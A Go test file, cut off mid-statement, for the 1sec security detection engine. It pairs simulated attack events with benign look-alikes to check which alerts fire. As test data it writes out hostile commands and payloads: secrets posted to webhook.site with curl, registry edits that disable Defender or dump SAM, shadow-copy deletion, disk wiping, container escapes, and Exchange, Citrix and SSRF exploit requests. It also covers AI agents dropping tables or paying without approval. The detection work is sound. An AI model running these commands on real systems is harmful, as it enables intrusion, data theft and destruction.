package builtin

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

type pair struct {
	name string
	want string // an alert that must be raised; empty when nothing may be loud
	attack
}

func story(name, want string, events ...core.SecurityEvent) pair {
	return pair{name, want, attack{name: name, gap: time.Minute, make: func(int) []core.SecurityEvent { return events }}}
}

func many(name, want string, n int, gap time.Duration, one func(i int) core.SecurityEvent) pair {
	return pair{name, want, attack{name: name, n: n, gap: gap, make: func(i int) []core.SecurityEvent { return []core.SecurityEvent{one(i)} }}}
}

func tell(t *testing.T, pairs []pair) {
	t.Helper()
	for _, p := range pairs {
		t.Run(p.name, func(t *testing.T) {
			loud, alerts := notice(t, p.attack)
			if p.want == "" && loud {
				t.Errorf("raised %s", alerts)
			}
			if p.want != "" && !strings.Contains(alerts, p.want) {
				t.Errorf("want %s, got %q", p.want, alerts)
			}
		})
	}
}

// Attacks that an earlier version missed, each with the honest work next to it.
func TestThirdRoundSignIns(t *testing.T) {
	const out, away, in = "45.89.127.12", "203.0.114.9", "10.1.1.5"
	code := func(app string) core.SecurityEvent {
		return said("oauth_token", out, fields{"username": "anna@corp.example", "grant_type": "urn:ietf:params:oauth:grant-type:device_code", "app_id": app})
	}
	ticket := func(user, service string) core.SecurityEvent {
		return said("auth_success", in, fields{"username": user, "auth_protocol": "kerberos", "ticket_type": "TGS", "service_name": service, "encryption_type": "rc4-hmac"})
	}
	tell(t, []pair{
		story("code for the program that registers computers", "HIGH device_code_takeover", code("29d9ed98-a469-4536-ade2-f981bc1d605e")),
		story("code for a command line tool", "", code("04b07795-8ddb-461a-bbee-02f9e1bf7b46")),
		story("help desk reset, then a new phone from the internet", "HIGH account_handover",
			said("password_reset", in, fields{"username": "anna", "initiated_by": "helpdesk3"}),
			said("mfa_attempt", away, fields{"username": "anna", "action": "register new authenticator", "success": true})),
		story("own reset, then a new phone", "",
			said("password_reset", away, fields{"username": "anna", "initiated_by": "anna"}),
			said("mfa_attempt", away, fields{"username": "anna", "action": "register new authenticator", "success": true})),
		story("rule hides warnings", "HIGH mailbox_rule", said("user_updated", away, fields{"user_id": "anna@corp.example", "action": "New inbox rule", "new_value": "subject contains phishing, hacked: move to RSS Feeds, mark as read"})),
		story("rule sorts a newsletter", "", said("user_updated", in, fields{"user_id": "anna@corp.example", "action": "New inbox rule", "new_value": "from news@shop.example: move to Reading"})),
		story("copy of the directory", "CRITICAL dcsync", said("credential_access", in, fields{"username": "trainee", "method": "DS-Replication-Get-Changes-All"})),
		many("many weak tickets", "kerberoasting", 12, time.Second, func(i int) core.SecurityEvent { return ticket("trainee", fmt.Sprintf("MSSQLSvc/db%d", i)) }),
		many("office mistypes", "", 60, 9*time.Second, func(i int) core.SecurityEvent {
			if i%3 > 0 {
				return said("auth_success", "80.152.10.7", fields{"username": fmt.Sprint("p", i)})
			}
			return said("auth_failure", "80.152.10.7", fields{"username": fmt.Sprint("p", i)})
		}),
		many("phone keeps the old password", "", 30, 10*time.Minute, func(i int) core.SecurityEvent {
			if i == 0 {
				return said("password_changed", in, fields{"username": "anna"})
			}
			return said("auth_failure", "10.1.1.77", fields{"username": "anna"})
		}),
		many("one attacker with a whole IPv6 network", "CRITICAL password_spray", 60, time.Second, func(i int) core.SecurityEvent {
			return said("auth_failure", fmt.Sprintf("2a01:4f8:1:2::%x", i+1), fields{"username": fmt.Sprint("p", i)})
		}),
	})
}

func TestThirdRoundMessages(t *testing.T) {
	const out = "203.0.114.9"
	mail := func(from, auth, text string, more ...string) core.SecurityEvent {
		_, domain, _ := strings.Cut(from, "@")
		d := fields{"sender": from, "sender_domain": domain, "body": text, "recipient": "anna@corp.example", "headers": fields{"Authentication-Results": auth}}
		for i := 0; i < len(more); i += 2 {
			d[more[i]] = more[i+1]
		}
		return said("email_received", out, d)
	}
	const pass, none = "spf=pass dkim=pass dmarc=pass", "spf=fail dmarc=fail"
	forgedNote := mail("it@corp.example", none, "Your mailbox password expires today. Keep access: https://corp-login.example.net/x")
	forgedNote.Details["headers"] = "Authentication-Results: mx.corp.example; dmarc=fail\nX-Note: dmarc=pass"
	voice := func(kind, claimed, words string) core.SecurityEvent {
		return core.SecurityEvent{Type: kind, SourceIP: out, Summary: "call from external tenant", Details: fields{"claimed_identity": claimed, "caller_id": "+39 351 555", "quoted_content": words}}
	}
	cert := func(requester, upn string) core.SecurityEvent {
		return said("cert_issued", "10.1.1.5", fields{"requester": requester, "upn": upn, "purpose": "Client Authentication"})
	}
	tls := func(more fields) core.SecurityEvent {
		e := said("tls_connection", "10.1.1.5", fields{"server_name": "s", "tls_version": "TLS1.2"})
		e.DestIP = "64.176.41.20"
		for k, v := range more {
			e.Details[k] = v
		}
		return e
	}
	tell(t, []pair{
		story("meeting number is a sign-in code", "HIGH credential_lure", mail("chair@forum.example", pass, "Join at https://microsoft.com/devicelogin and enter Meeting ID: FQKRM7TZB")),
		story("guide for a command line tool", "", mail("chair@forum.example", pass, "Open https://microsoft.com/devicelogin and type the code that the program shows you.")),
		story("secret takeover, German", "HIGH secret_payment_order", mail("k.vollmer@freepost.example.net", pass, "Wir schließen eine Übernahme ab, von der noch niemand wissen darf. Bitte überweisen Sie 248.700 EUR. Rufen Sie mich nicht an.", "claimed_identity", "Dr. Vollmer, Vorstand")),
		story("secret present", "", mail("tom@corp.example", pass, "Please don't tell Peter: we collect 10 EUR each for the present. Pay me by Friday.")),
		story("secret order by voice, Italian", "HIGH secret_payment_order", voice("audio_message", "Amministratore delegato", "Ciao, prepara subito una copertura da 900 mila euro e non parlarne con l'ufficio.")),
		story("help desk calls from outside", "HIGH help_desk_scam", voice("voice_call", "Help Desk Manager", "Please open Quick Assist and type the code I give you.")),
		story("supplier calls about a bill", "", voice("voice_call", "Shop AG", "Our invoice from May is still open, please pay it this week.")),
		story("gift cards, Thai", "HIGH gift_card_request", said("message_received", out, fields{"claimed_identity": "ผู้อำนวยการโรงเรียน", "sender": "new", "body": "ช่วยซื้อบัตรของขวัญ 10 ใบ ขูดแล้วถ่ายรูปรหัสส่งมา"})),
		story("shop gives cards away", "", mail("news@shop.example", pass, "Get a $10 Amazon gift card for every friend. Share your code!")),
		story("letter changed in a partner's name", "HIGH domain_spoof", mail("a@menuiserie-dubreui1.example", pass, "Bonjour", "in_reply_to", "<b81f@menuiserie-dubreuil.example>")),
		story("letter changed in our own name", "HIGH domain_spoof", mail("cfo@harbourline-grp.example", pass, "Hello", "recipient", "k@harbourline-group.example")),
		story("two servers of one owner", "", mail("a@mail1.shop.example", pass, "Hello", "in_reply_to", "<b81f@mail2.shop.example>")),
		story("sender writes his own proof", "HIGH credential_lure", forgedNote),
		story("own domain with a valid proof", "MEDIUM credential_lure", mail("it@corp-help.example", pass, "This is the IT help desk. Your mailbox password expires today. Keep access: https://x.example.net/x")),
		story("renewal of a real program", "", mail("billing@teamviewer.example", pass, "Your TeamViewer subscription renews for 49 EUR. To cancel call +1 888 555 0147.")),
		story("new customer account, German", "", mail("info@laden.example", pass, "Ihr neues Konto ist eröffnet. Bezahlen Sie bequem per Karte.", "headers", "")),
		story("answer in the own thread", "", mail("i.haug@corp.example", pass, "Hallo zusammen, ich kaufe morgen die Geschenkkarte.", "in_reply_to", "<77c1@corp.example>")),
		story("name so long that it cannot exist", "", mail("a@xn--"+strings.Repeat("a", 200000), pass, "Hello")),

		story("clerk's certificate for the administrator", "CRITICAL certificate_for_other_user", said("cert_issued", "10.1.1.5", fields{"issuer": "CN=CA", "purpose": "clientAuth", "component": `template VPN; requester CORP\l.moreau; subject alternative name UPN=administrator@corp.example`})),
		story("computer account asks for the administrator", "CRITICAL certificate_for_other_user", cert(`CORP\DESKTOP-EVIL$`, "administrator@corp.example")),
		story("short sign-in name, long mail name", "", cert(`CORP\aschmidt`, "anna.schmidt@corp.example")),
		story("certificate that the bank did not order", "HIGH unexpected_certificate", said("cert_issued", "", fields{"domain": "signin.bank.example", "issuer": "CN=X", "component": "ct-monitor: issuer not in CAA record"})),
		story("certificate as ordered", "", said("cert_issued", "", fields{"domain": "signin.bank.example", "issuer": "CN=X", "component": "ct-monitor: issuer in CAA record"})),
		story("remote control tool", "CRITICAL attack_tool_certificate", tls(fields{"issuer": "CN=Major Cobalt Strike, O=cobaltstrike"})),
		story("old but accepted protection", "", tls(fields{"cipher_suite": "TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA256", "key_exchange": "ECDHE"})),
		story("expiry not known", "", said("cert_expiry", "", fields{"domain": "a.example", "days_until_expiry": "unknown"})),
		story("begins tomorrow", "MEDIUM cert_not_yet_valid", said("certificate_event", "", fields{"domain": "a.example", "issuer": "CN=CA", "days_until_valid": 1.0, "days_until_expiry": 364.0})),
		story("nobody vouches for it", "LOW cert_unknown_authority", said("certificate_event", "10.0.0.5", fields{"domain": "a.example", "server_name": "a.example", "chain_status": "unable to get local issuer certificate"})),
		story("expired yesterday", "CRITICAL cert_expiry", said("cert_expiry", "", fields{"domain": "a.example", "days_until_expiry": -1.0})),
	})
}

func TestThirdRoundPackages(t *testing.T) {
	const npm = "https://registry.npmjs.org"
	pack := func(kind string, more ...string) core.SecurityEvent {
		d := fields{"package_name": "some-library-name", "version": "1.2.3", "registry": npm}
		for i := 0; i < len(more); i += 2 {
			d[more[i]] = more[i+1]
		}
		return said(kind, "10.1.1.5", d)
	}
	build := func(kind string, more ...string) core.SecurityEvent {
		d := fields{"pipeline_name": "ci.yml"}
		for i := 0; i < len(more); i += 2 {
			d[more[i]] = more[i+1]
		}
		return said(kind, "10.1.1.5", d)
	}
	flow := func(text string) core.SecurityEvent {
		return build("pipeline_config_change", "pipeline_config", "on: issue_comment\njobs:\n  a:\n    steps:\n"+text)
	}
	artifact := func(more ...string) core.SecurityEvent {
		d := fields{"artifact_name": "svc:1", "version": "1", "signature": "valid"}
		for i := 0; i < len(more); i += 2 {
			d[more[i]] = more[i+1]
		}
		return said("artifact_deploy", "10.1.1.5", d)
	}
	tell(t, []pair{
		story("one letter too many", "HIGH typosquat", pack("package_install", "package_name", "expresss-validator")),
		story("letters in the wrong order", "HIGH typosquat", pack("package_install", "package_name", "lodahs")),
		story("a real library with a similar name", "", pack("package_install", "package_name", "preact"), pack("package_install", "package_name", "fastify"), pack("package_install", "package_name", "nuxt")),
		story("install script sends all settings away", "CRITICAL hostile_package_code", pack("package_install", "postinstall_script", "node collect.js  # posts process.env to 45.61.136.40")),
		story("install script fetches its own program", "", pack("package_install", "postinstall_script", "node install.js  # https.get(process.env.npm_config_mirror)")),
		story("company name from the public shelf", "CRITICAL dependency_confusion", pack("dependency_add", "version", "9999.10.1", "scope", "internal name, previous source pypi.intern.example")),
		story("version that nobody reaches", "MEDIUM dependency_confusion", pack("dependency_add", "version", "9999.10.1")),
		story("versions by year and by browser", "", pack("dependency_add", "version", "2026.4.1"), pack("dependency_add", "version", "143.0.2")),
		story("wallet address swapped, in words", "CRITICAL malicious_package_release", pack("package_update", "code_snippet", "if window.ethereum: hook fetch, replace recipient with nearest-looking wallet address")),
		story("wallet library shows an address", "", pack("package_update", "code_snippet", "if (window.ethereum) showAddress(account)")),
		story("start-up file, encoded", "CRITICAL hostile_package_code", pack("package_install", "install_script", "writes site-packages/x_init.pth with one long encoded import line")),
		story("invisible orders", "CRITICAL hostile_package_code", pack("package_install", "artifact_preview", "decode('\ufe01\ufe07\ufe0b\ufe02\ufe0c\ufe05')")),
		story("emoji", "", pack("package_install", "artifact_preview", "ok ❤️ ✔️ 🏴\U000e0067\U000e0062\U000e0065\U000e006e\U000e0067\U000e007f")),
		story("own release log", "", pack("package_update", "build_log", "using .npmrc\nnpm publish --provenance\ndone")),
		many("worm publishes", "HIGH package_worm", 6, time.Second, func(i int) core.SecurityEvent {
			return pack("package_update", "package_name", fmt.Sprint("@x/part-", i), "action", "publish", "user", "m", "postinstall_script", "node bundle.js", "provenance", "none")
		}),
		many("release without install scripts", "", 30, time.Second, func(i int) core.SecurityEvent {
			return pack("package_update", "package_name", fmt.Sprint("@x/part-", i), "action", "publish", "user", "m", "provenance", "verified")
		}),
		many("all tags on one commit", "CRITICAL release_tags_moved", 7, time.Second, func(i int) core.SecurityEvent {
			return build("cicd_event", "action", "git.push", "hash", "0e58ed8671d6", "scope", fmt.Sprint("refs/tags/v45.0.", i))
		}),
		many("release moves three tags", "", 3, time.Second, func(i int) core.SecurityEvent {
			return build("cicd_event", "action", "git.push", "hash", "0e58ed8671d6", "scope", []string{"refs/tags/v4", "refs/tags/v4.2", "refs/tags/v4.2.1"}[i])
		}),
		story("worm by name", "CRITICAL package_worm", build("pipeline_run", "pipeline_name", "shai-hulud-workflow.yml")),
		story("team looks for the worm", "", build("pipeline_run", "pipeline_name", "scan-for-shai-hulud.yml")),
		story("secrets to a drop site", "CRITICAL cicd_secret_exposure", build("pipeline_config_change", "diff", "+ on: push\n+     run: curl -d \"$SECRETS_B64\" https://webhook.site/bb8c")),
		story("strangers' code with keys, as a diff", "HIGH workflow_script_injection", build("pipeline_config_change", "diff", "- on: pull_request\n+ on: pull_request_target\n+ ref: ${{ github.event.pull_request.head.sha }}")),
		story("hole inside a text block", "CRITICAL workflow_script_injection", flow("      - run: |\n          cat <<X\n          title: ${{ github.event.comment.body }}\n          X\n")),
		story("whole event in a command", "CRITICAL workflow_script_injection", flow("      - run: echo '${{ toJSON(github.event) }}'\n")),
		story("title in the text of an answer", "", flow("      - uses: x/comment@0e58ed8671d6b60d0890c21b07f8835ace038e67\n        with:\n          body: |\n            Thanks for ${{ github.event.issue.title }}\n")),
		story("warning in a comment line", "", flow("      # never write run: echo ${{ github.event.issue.title }}\n      - run: make\n")),
		story("name of the project's own branch", "", flow("      - run: git diff ${{ github.event.pull_request.base.ref }}\n")),
		story("step differs from its pinned commit", "CRITICAL integrity_violation", build("cicd_event", "action", "x/changed-files@v45", "expected_hash", "c3a1bb2c", "hash", "0e58ed86")),
		story("policy passed, written in short", "", artifact("provenance_policy_result", "pass")),
		story("signature missing", "HIGH unsigned_artifact", artifact("signature", "missing", "provenance", "x")),
		story("program is not the one that was built", "CRITICAL integrity_violation", artifact("provenance", "x", "hash", "aa11", "expected_hash", "bb22")),
		story("planned library updates", "", said("sbom_scan", "", fields{"artifact_name": "a", "critical_count": 0, "high_count": 3, "build_log": "3 high: scheduled; 0 known exploited"})),
	})
}

func TestThirdRoundPrograms(t *testing.T) {
	const pc = "10.1.1.5"
	on := func(kind, host string, d fields) core.SecurityEvent {
		d["hostname"] = host
		return said(kind, pc, d)
	}
	run := func(program, parent, line string) core.SecurityEvent {
		return on("process_start", "pc1", fields{"process_name": program, "parent_process": parent, "command_line": line})
	}
	file := func(kind, program, path string) core.SecurityEvent {
		return on(kind, "pc1", fields{"process_name": program, "path": path})
	}
	vm := func(action, name, path string) core.SecurityEvent {
		return on("hypervisor_activity", "vcenter", fields{"action": action, "vm_name": name, "path": path})
	}
	keys := func(host, parent string) core.SecurityEvent {
		return on("process_execution", host, fields{"process_name": "manage-bde.exe", "parent_process": parent, "command_line": "manage-bde -protectors -delete C:"})
	}
	note := func(host, folder, name string) core.SecurityEvent {
		e := said("file_created", "", fields{"path": "/srv/" + folder + "/" + name, "process_name": "x"})
		if host != "" {
			e.Details["hostname"] = host
		}
		return e
	}
	shadows := func(host string) core.SecurityEvent {
		return said("process_execution", "", fields{"hostname": host, "process_name": "vssadmin.exe", "command_line": "vssadmin delete shadows /all"})
	}
	tell(t, []pair{
		story("protection off in the registry", "HIGH protection_disabled", run("reg.exe", "cmd.exe", `reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f`)),
		story("protection on in the registry", "", run("reg.exe", "cmd.exe", `reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 0 /f`)),

		story("setting of an ordinary program", "", run("reg.exe", "cmd.exe", `reg add "HKCU\Software\Shop" /v Colour /t REG_SZ /d blue /f`)),
		story("passwords kept in plain text again", "HIGH lolbin_abuse", run("reg.exe", "cmd.exe", `reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f`)),
		story("accounts of the computer saved", "HIGH lolbin_abuse", run("reg.exe", "cmd.exe", `reg save HKLM\SAM sam.hive`)),
		story("task for the nightly backup", "", run("schtasks.exe", "cmd.exe", `schtasks /create /tn Backup /tr "C:\Program Files\Backup\run.exe" /sc daily`)),
		story("task that starts a file from an open folder", "HIGH lolbin_abuse", run("schtasks.exe", "cmd.exe", `schtasks /create /tn Update /tr C:\ProgramData\xd.exe /sc hourly /ru SYSTEM`)),
		story("developer opens Linux", "", run("wsl.exe", "explorer.exe", "wsl.exe -d Ubuntu")),
		story("who am I", "", run("whoami.exe", "cmd.exe", "whoami /all")),
		story("many questions in a row", "HIGH lolbin_abuse", run("whoami.exe", "cmd.exe", "whoami /priv"), run("net.exe", "cmd.exe", "net group /domain"), run("nltest.exe", "cmd.exe", "nltest /domain_trusts"), run("net.exe", "cmd.exe", "net localgroup administrators")),

		story("secrets out of the build agent", "CRITICAL credential_dump", on("command_execution", "runner1", fields{"process_name": "python3", "command_line": "sudo python3 dump.py", "path": "/proc/2210/mem", "target": "Runner.Worker"})),
		story("debugger reads its own program", "", on("command_execution", "dev1", fields{"process_name": "gdb", "command_line": "gdb ./app", "path": "/proc/2210/mem", "target": "app"})),
		story("build agent with the name of a worm", "CRITICAL package_worm", run("config.sh", "node", "./config.sh --url https://github.com/acme/web --unattended --token x --name SHA1HULUD")),
		story("looking for the worm", "", run("git", "bash", "git clone https://github.com/acme/shai-hulud-detect"), run("grep", "bash", "grep -r sha1hulud .")),
		story("whole home searched for keys", "HIGH credential_store_copy", run("trufflehog", "node", "trufflehog filesystem /home/dev --json")),
		story("own project searched for keys", "", run("trufflehog", "bash", "trufflehog filesystem ./src --json")),

		story("virtual hosts accept any program", "HIGH esxi_config_tamper", on("esxi_command", "esx1", fields{"command_line": "esxcli system settings kernel set -s execInstalledOnly -v FALSE"})),
		story("virtual hosts accept only installed programs", "", on("esxi_command", "esx1", fields{"command_line": "esxcli system settings kernel set -s execInstalledOnly -v TRUE"})),
		story("disk of a domain controller", "CRITICAL vm_disk_attached", vm("VmPoweredOffEvent", "DC02", ""), vm("VmReconfiguredEvent", "OLD-APP", "[ds1] DC02/DC02.vmdk")),
		story("backup attaches the disk of a running machine", "", vm("VmReconfiguredEvent", "VEEAM-PROXY", "[ds1] DC02/DC02.vmdk")),
		story("machine gets its own new disk", "", vm("VmPoweredOffEvent", "APP1", ""), vm("VmReconfiguredEvent", "APP1", "[ds1] APP1/APP1_1.vmdk")),
		many("remote shell on every host", "HIGH esxi_config_tamper", 4, time.Minute, func(i int) core.SecurityEvent {
			return on("hypervisor_activity", fmt.Sprint("esx", i), fields{"action": "HostServiceStartedEvent", "target": "TSM-SSH"})
		}),
		story("remote shell on one host", "", on("hypervisor_activity", "esx1", fields{"action": "HostServiceStartedEvent", "target": "TSM-SSH"})),

		many("rescue keys removed everywhere", "CRITICAL disk_keys_removed", 8, 4*time.Second, func(i int) core.SecurityEvent { return keys(fmt.Sprint("pc", i), "wscript.exe") }),
		story("rescue key changed on one computer", "MEDIUM disk_keys_removed", keys("pc1", "powershell.exe")),

		story("start-up file replaced", "CRITICAL firmware_tampering", on("bootloader_change", "pc1", fields{"path": `\EFI\Microsoft\Boot\bootmgfw.efi`, "new_hash": "aa", "expected_hash": "bb"})),
		story("new disk", "",
			on("command_execution", "srv", fields{"process_name": "parted", "command_line": "parted /dev/sdd mklabel gpt", "target": "/dev/sdd"}),
			on("partition_write", "srv", fields{"process_name": "parted", "target": "/dev/sdd", "offset": 0.0}),
			on("command_execution", "srv", fields{"process_name": "mkfs.ext4", "command_line": "mkfs.ext4 -L media /dev/sdd1"})),
		story("system disk formatted", "CRITICAL wiper_activity", on("command_execution", "srv", fields{"process_name": "mkfs.ext4", "command_line": "mkfs.ext4 /dev/sda1"})),
		story("unknown program writes the layout", "CRITICAL partition_destroy", on("partition_write", "srv", fields{"process_name": "svc", "target": "/dev/sdd", "offset": 0.0})),
		many("one disk after the other", "CRITICAL wiper_activity", 5, time.Second, func(i int) core.SecurityEvent {
			dev := fmt.Sprintf("/dev/sd%c", 'b'+i)
			return on("command_execution", "srv", fields{"process_name": "mkfs.ext4", "command_line": "mkfs.ext4 " + dev})
		}),

		many("photos get new names", "", 300, 100*time.Millisecond, func(i int) core.SecurityEvent {
			return on("file_renamed", "studio", fields{"process_name": "rename.exe", "path": fmt.Sprintf(`P:\DSC_%d.NEF`, i), "new_path": fmt.Sprintf(`P:\Lisbon_%d.NEF`, i), "entropy_before": 7.71, "entropy": 7.71})
		}),
		many("system update", "", 60, time.Second, func(i int) core.SecurityEvent {
			return file("file_modified", "dpkg", fmt.Sprintf("/usr/lib/x86_64-linux-gnu/perl/part%d.so", i))
		}),
		many("compiler at work", "", 200, 50*time.Millisecond, func(i int) core.SecurityEvent {
			return file("file_created", "rustc.exe", fmt.Sprintf(`C:\src\app\target\debug\unit_%d.dll`, i))
		}),
		story("system library from nowhere", "HIGH suspicious_file", file("file_modified", "kworkerd", "/usr/lib/x86_64-linux-gnu/libnss_x.so")),
		story("page dropped into the web folder", "HIGH suspicious_file", file("file_created", "w3wp.exe", `C:\inetpub\wwwroot\layouts\info.aspx`)),
		story("program from a download folder", "HIGH suspicious_file", file("file_created", "chrome.exe", `C:\Users\Public\Downloads\invoice.exe`)),

		story("read-only mount does not excuse the shell behind it", "HIGH container_host_access", run("docker", "bash", "docker run -v /:/host:ro mon; docker run -v /:/host alpine chroot /host sh")),
		story("monitoring container", "", run("docker", "bash", "docker run -d -v /:/host:ro,rslave mon")),
		story("crash hook with a pipe to a foreign program", "CRITICAL container_escape", run("sh", "runc", `sh -c 'echo "|/usr/lib/x/evil" > /proc/sys/kernel/core_pattern'`)),

		// A collector that names no computer speaks for many of them.
		story("sign and note on one computer", "CRITICAL ransom_note", shadows("pc7"), note("pc7", "a", "readme.txt")),
		story("two words that only sound alike", "", note("pc7", "books", "kings-ransomed-heir.txt")),
	})
	_, alerts := notice(t, story("", "", shadows("pc7"), note("", "a", "readme.txt")).attack)
	if strings.Contains(alerts, "CRITICAL ransom_note") {
		t.Errorf("a sign on one computer spoke for a file on another: %s", alerts)
	}
}

func TestThirdRoundWeb(t *testing.T) {
	const out = "146.70.52.9"
	req := func(kind, method, path string, status int, more fields) core.SecurityEvent {
		d := fields{"method": method, "path": path, "status_code": status}
		for k, v := range more {
			d[k] = v
		}
		return said(kind, out, d)
	}
	guess := func(n int) core.SecurityEvent {
		var b strings.Builder
		for i := range n {
			fmt.Fprintf(&b, "a%d: verifyOtp(user:\"m\", code:\"%06d\"){token} ", i, i)
		}
		return req("graphql_request", "POST", "/graphql", 200, fields{"operation_name": "verify", "query": "mutation verify { " + b.String() + "}"})
	}
	search := func(word string) core.SecurityEvent {
		return req("api_request", "GET", "/v1.0/me/messages", 200, fields{"query": `$search="` + word + `"&$top=100`, "user_id": "r.okafor@corp.example"})
	}
	video := func(src string) core.SecurityEvent {
		return req("http_request", "POST", "/cms/articles/8812", 200, fields{"body": `{"html":"<p>Watch:</p><iframe width=\"560\" src=\"` + src + `\" allowfullscreen></iframe>"}`})
	}
	pay := func(i, status int) core.SecurityEvent {
		return req("http_request", "POST", "/api/payments", status, fields{"request_no": i})
	}
	invoice := func(i int, role, scope string) core.SecurityEvent {
		return req("api_request", "GET", fmt.Sprint("/api/v1/invoices/", 7700+i), 200, fields{"resource_id": fmt.Sprint(7700 + i), "user_id": "org-valemont", "user_role": role, "auth_scope": scope})
	}
	tell(t, []pair{
		story("command inside a server action", "CRITICAL known_exploit", req("http_request", "POST", "/", 500, fields{"headers": fields{"Next-Action": "x"}, "body": `{"then":"$1:__proto__:then","_response":{"_prefix":"x"}}`})),
		story("ordinary server action", "", req("http_request", "POST", "/", 200, fields{"headers": fields{"Next-Action": "7f3a"}, "body": `[{"name":"Anna"}]`})),
		story("gateway memory", "CRITICAL known_exploit", req("http_request", "POST", "/p/u/doAuthentication.do", 200, fields{"body": "login"})),
		story("gateway sign-in", "", req("http_request", "POST", "/p/u/doAuthentication.do", 200, fields{"body": "login=anna&passwd=x"})),

		story("Exchange detour", "CRITICAL known_exploit", req("http_request", "GET", "/autodiscover/autodiscover.json", 200, fields{"query": "@shop.example/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@shop.example"})),
		story("Exchange detour in one line", "HIGH known_exploit", req("http_request", "POST", "/autodiscover/autodiscover.json?a=b%40c.d%2Fpowershell%2F", 404, fields{})),
		story("mail programs ask for their server", "", req("http_request", "GET", "/autodiscover/autodiscover.json", 200, fields{"query": "Email=ann%40shop.example&Protocol=EWS&RedirectCount=1"}),
			req("http_request", "GET", "/autodiscover/autodiscover.json/v1.0/ann@shop.example", 200, fields{"query": "Protocol=ActiveSync"}), req("http_request", "POST", "/ews/exchange.asmx", 200, fields{}), req("http_request", "POST", "/mapi/nspi/?MailboxId=7d1a@shop.example", 200, fields{})),
		story("Citrix detour", "HIGH injection_detected", req("http_request", "GET", "/vpn/../vpns/cfg/smb.conf", 200, fields{})),
		story("Citrix detour in a head line", "HIGH known_exploit", req("http_request", "GET", "/vpns/portal/a.xml", 403, fields{"headers": fields{"NSC_USER": "../../../netscaler/portal/templates/a"}})),
		story("Citrix pages", "", req("http_request", "GET", "/vpn/index.html", 200, fields{}), req("http_request", "GET", "/vpns/portal/homepage.html", 200, fields{"headers": fields{"NSC_USER": "ann"}}), req("http_request", "GET", "/vpn/js/rdx/core/lang/rdx_en.json", 200, fields{})),

		story("inner address in another spelling", "CRITICAL ssrf_via_api", req("api_request", "POST", "/api/preview", 200, fields{"url_param": "url", "body": `{"url":"http://[::ffff:a9fe:a9fe]/latest/meta-data/"}`})),
		story("server fetched its keys", "CRITICAL ssrf_via_api", req("api_response", "", "/api/preview", 200, fields{"upstream_url": "http://169.254.169.254/latest/meta-data/iam/"})),
		story("preview of a public page", "", req("api_request", "POST", "/api/preview", 200, fields{"url_param": "url", "body": `{"url":"https://news.example/a"}`}), req("api_response", "", "/api/preview", 200, fields{"upstream_url": "https://news.example/a"})),

		story("many codes in one request", "HIGH graphql_alias_abuse", guess(4)),
		story("one code", "", guess(1)),
		story("mailbox searched for passwords", "HIGH mailbox_secret_search", search("password"), search("admin"), search("anydesk")),
		story("own mail searched", "", search("password"), search("holiday"), search("invoice")),

		story("video in an article", "", video("https://www.youtube-nocookie.com/embed/aqz-KE-bpKQ")),
		story("frame of an unknown site", "injection_detected", video("https://youtube.com.evil.example/embed/x")),

		many("stolen cards", "HIGH card_testing", 30, 5*time.Second, func(i int) core.SecurityEvent { return pay(i, 402) }),
		many("busy shop behind one address", "", 90, 2*time.Second, func(i int) core.SecurityEvent {
			return pay(i, map[bool]int{true: 402, false: 201}[i%3 == 0])
		}),
		many("customer's own program", "", 200, time.Second, func(i int) core.SecurityEvent { return invoice(i, "integration", "invoices:read org-valemont") }),
		many("person takes all invoices", "bola", 200, time.Second, func(i int) core.SecurityEvent { return invoice(i, "customer", "invoices:read") }),
	})
}

func TestThirdRoundAssistants(t *testing.T) {
	const thief = "194.48.251.30"
	agent := func(kind string, d fields) core.SecurityEvent {
		d["agent_id"] = "helper"
		return said(kind, "10.4.1.5", d)
	}
	try := func(i int, limit any) core.SecurityEvent {
		return said("llm_api_call", thief, fields{"user": "svc-docs", "model": fmt.Sprint("model-", i), "status_code": 400, "parameters": fields{"max_tokens_to_sample": limit}})
	}
	pay := func(limit float64, more fields) core.SecurityEvent {
		d := fields{"recipient": "Coffee Ltd", "amount": 184.5, "currency": "EUR", "spending_limit": limit, "approval_required": true, "authorized": true, "executed": true}
		for k, v := range more {
			d[k] = v
		}
		return agent("agent_payment", d)
	}
	drop := func(target string, more fields) core.SecurityEvent {
		d := fields{"action": "execute_sql", "tool": "db_admin", "target": target, "content": "DROP TABLE companies;"}
		for k, v := range more {
			d[k] = v
		}
		return agent("agent_action", d)
	}
	tell(t, []pair{
		many("key tried on models that refuse", "HIGH model_key_tested", 5, 2*time.Second, func(i int) core.SecurityEvent { return try(i, -1) }),
		many("one program with a wrong setting", "", 20, 2*time.Second, func(int) core.SecurityEvent { return try(1, -1) }),
		many("one key, very many models", "MEDIUM shared_model_key", 12, 3*time.Second, func(i int) core.SecurityEvent {
			return said("llm_api_call", thief, fields{"user": "key c81f", "model": fmt.Sprint("large-", i), "status_code": 200})
		}),
		many("own machines of one cloud network", "", 40, 3*time.Second, func(i int) core.SecurityEvent {
			return said("llm_api_call", fmt.Sprint("154.216.17.", i+1), fields{"user": "svc-docs", "model": "large", "status_code": 200})
		}),
		story("live tables dropped in a freeze", "CRITICAL agent_deletes_data", drop("prod-customers", fields{"approval_required": true, "approval_given": false})),
		story("live tables dropped with approval", "", drop("prod-customers", fields{"approval_required": true, "approval_given": true})),
		story("test tables dropped", "", drop("test-db", nil)),
		story("payment within the limit, approver not named", "", pay(250, nil)),
		story("payment over the limit, approver not named", "agent_payment_no_delegation", pay(100, nil)),
		story("training data differs from the approved copy", "HIGH data_integrity_violation", said("training_data_update", "10.4.1.6", fields{"dataset_id": "loans", "author": "labeler-91", "source": "manual upload", "record_count": 800, "hash": "c2093e", "expected_hash": "77ad01"})),
		story("training data as expected", "", said("training_data_update", "10.4.1.6", fields{"dataset_id": "loans", "author": "labeler-91", "source": "manual upload", "record_count": 800, "hash": "C2093E", "expected_hash": "c2093e"})),
		story("same rights in another spelling", "",
			agent("token_exchange_request", fields{"scopes": "email profile https://graph.example/Mail.Read"}),
